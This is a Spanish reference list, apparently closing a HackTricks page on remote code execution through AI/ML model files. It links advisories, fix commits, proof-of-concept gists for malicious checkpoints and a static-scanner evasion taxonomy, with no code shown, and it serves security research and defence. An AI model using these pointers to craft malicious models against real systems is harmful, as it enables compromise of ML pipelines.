- [5] [Blog de ZDI: CVE-2025-23298: cómo obtener ejecución remota de código en NVIDIA Merlin](https://www.thezdi.com/blog/2025/9/23/cve-2025-23298-getting-remote-code-execution-in-nvidia-merlin)
- [6] [Aviso de ZDI: ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)
- [7] [Commit de la corrección de Transformers4Rec b7eaea5 (PR #802)](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903)
- [8] [Cargador vulnerable anterior a la corrección (gist)](https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js)
- [9] [Prueba de concepto de un punto de control malicioso (gist)](https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js)
- [10] [Cargador posterior a la corrección (gist)](https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js)
- [11] [Transformers de Hugging Face](https://github.com/huggingface/transformers)
- [12] [Unit 42: ejecución remota de código con formatos y bibliotecas modernos de IA/ML](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/)
- [13] [Documentación de Hydra instantiate](https://hydra.cc/docs/advanced/instantiate_objects/overview/)
- [14] [Commit de la lista de bloqueo de Hydra (advertencia sobre RCE)](https://github.com/facebookresearch/hydra/commit/4d30546745561adf4e92ad897edb2e340d5685f0)
- [15] [Check Point Research: de SQLi a RCE: explotación del Checkpointer de LangGraph](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/)
- [16] [Cómo convertir vulnerabilidades Archive Slip en recompensas de alto valor por errores de IA/ML](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties)
- [17] [Aviso de Snyk y prueba de concepto de PyFunc: CVE-2024-37054](https://security.snyk.io/vuln/SNYK-PYTHON-MLFLOW-7210300)
- [18] [Fuente de MLflow: PyFunc `model.py`](https://github.com/mlflow/mlflow/blob/master/mlflow/pyfunc/model.py)
- [19] [API REST de MLflow: endpoints de descarga y carga de artefactos](https://mlflow.org/docs/latest/api_reference/rest-api.html)
- [20] [0xdf – HTB: SmartHire](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
- [21] [Taxonomía de evasión del escáner estático MLTracer de Binarly](https://raw.githubusercontent.com/binarly-io/ai-supply-chain-attacks-research/master/MLTracer/evasion.md)
- [22] [Binarly: detección de modelos maliciosos con MLTracer](https://binarly.io/blog/malicious-model-detection-mltracer)
- [23] [Implementación de almacenamiento de PyTorch `_load_from_bytes`](https://raw.githubusercontent.com/pytorch/pytorch/main/torch/storage.py)
- [24] [Asignación de compatibilidad de `find_class` de pickle en CPython](https://raw.githubusercontent.com/python/cpython/main/Lib/pickle.py)
- [25] [Asignación de importación de `_compat_pickle` de CPython](https://raw.githubusercontent.com/python/cpython/main/Lib/_compat_pickle.py)
- [26] [API torch.load de PyTorch](https://docs.pytorch.org/docs/stable/generated/torch.load.html)
- [27] [Módulo de acceso HTTP de Nginx: reglas de permitir/denegar con primera coincidencia](https://nginx.org/en/docs/http/ngx_http_access_module.html)
{{#include ../banners/hacktricks-training.md}}
